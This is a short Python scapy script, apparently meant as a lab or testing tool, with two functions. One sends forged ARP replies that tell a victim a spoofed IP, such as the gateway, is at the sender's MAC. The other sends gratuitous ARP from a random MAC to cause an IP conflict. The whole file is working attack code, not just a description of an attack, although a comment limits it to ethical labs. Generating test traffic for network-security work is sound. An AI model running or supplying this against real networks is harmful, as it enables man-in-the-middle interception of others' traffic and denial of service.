from scapy.all import ARP, send, get_if_hwaddr

# WARNING: This script is for ethical hacking lab, testing, and educational use only!
# Do NOT run against unauthorized targets.

def simulate_arp_spoof(target_ip, spoof_ip, interface):
    """
    Simulates an ARP spoofing attack by sending a malicious ARP reply.
    Claims that the spoof_ip is at the attacker's MAC address.
    """
    print(f"[*] Starting ARP spoofing simulation on {interface}")
    try:
        # Get our own MAC address for the specified interface
        attacker_mac = get_if_hwaddr(interface)
        print(f"[*] Using Attacker MAC: {attacker_mac}")
        
        # Build the malicious ARP Reply
        # op=2 (Reply)
        # pdst=target_ip (The victim we are lying to)
        # psrc=spoof_ip (The IP we are impersonating, e.g. the Gateway)
        # hwsrc=attacker_mac (Our MAC, telling victim to send traffic here)
        pkt = ARP(op=2, pdst=target_ip, psrc=spoof_ip, hwsrc=attacker_mac)
        
        # Send a burst to ensure victim caches it
        for i in range(5):
             send(pkt, verbose=0)
             
        print(f"[+] Sent ARP spoof: Claiming {spoof_ip} is at {attacker_mac} to victim {target_ip}")
    except Exception as e:
        print(f"[-] Error during ARP spoof simulation: {e}")


def simulate_duplicate_ip(ip, interface):
    """
    Simulates an IP conflict/duplicate IP scenario by sending Gratuitous ARP
    for an IP that is already in use, from a randomly generated MAC.
    """
    print(f"[*] Starting Duplicate IP simulation for {ip} on {interface}")
    import random
    
    # Generate random fake MAC
    fake_mac = "02:00:00:%02x:%02x:%02x" % (random.randint(0, 255),
                                            random.randint(0, 255),
                                            random.randint(0, 255))
                                            
    print(f"[*] Using Fake MAC: {fake_mac}")
    
    # Gratuitous ARP: Source and Destination IP are the same, sent as broadcast or to self
    pkt = ARP(op=2, pdst=ip, psrc=ip, hwsrc=fake_mac, hwdst="ff:ff:ff:ff:ff:ff")
    
    try:
        send(pkt, verbose=0)
        print(f"[+] Sent Gratuitous ARP claiming {ip} is at {fake_mac}")
    except Exception as e:
        print(f"[-] Error during Duplicate IP simulation: {e}")